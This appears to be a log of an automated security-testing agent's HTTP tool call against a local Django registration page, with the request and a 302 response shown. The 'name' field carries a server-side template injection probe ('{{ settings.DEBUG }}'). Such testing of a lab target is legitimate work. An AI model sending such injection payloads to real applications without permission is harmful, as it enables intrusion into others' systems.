# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-10
- **Identifier**: post_step1_settings_debug_ssti
- **Call ID**: 3IfJg9GlvxQ48zNyQpioyecgj44

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=BOJGfXokrMpA09MYroyNv16YZ8tdGhLI
    Referer: http://127.0.0.1:32795/accounts/register/step1/
https: auto
method: POST
post-params: csrfmiddlewaretoken=719jX2DKMPsFWtXliB11oUxaKUAUgpd4yFIP2PRU3rH5Msz9zPpEJLtYzSTXMwOC&name={{ settings.DEBUG }}&password=SstiTest123!
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step1/)
[info] request packet (517 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=BOJGfXokrMpA09MYroyNv16YZ8tdGhLI
Referer: http://127.0.0.1:32795/accounts/register/step1/
Content-Length: 142

csrfmiddlewaretoken=719jX2DKMPsFWtXliB11oUxaKUAUgpd4yFIP2PRU3rH5Msz9zPpEJLtYzSTXMwOC&name=%7B%7B+settings.DEBUG+%7D%7D&password=SstiTest123%21
[info] remote 127.0.0.1:32795 is open
[info] dns: 110ns, connect: 423.092µs, server: 17.482477ms, total: 18.834507ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-1599612970.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 04:16:37 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=8vgkxe9avel4dg12juv12zrwjq5serlx; expires=Thu, 03 Dec 2026 04:16:37 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
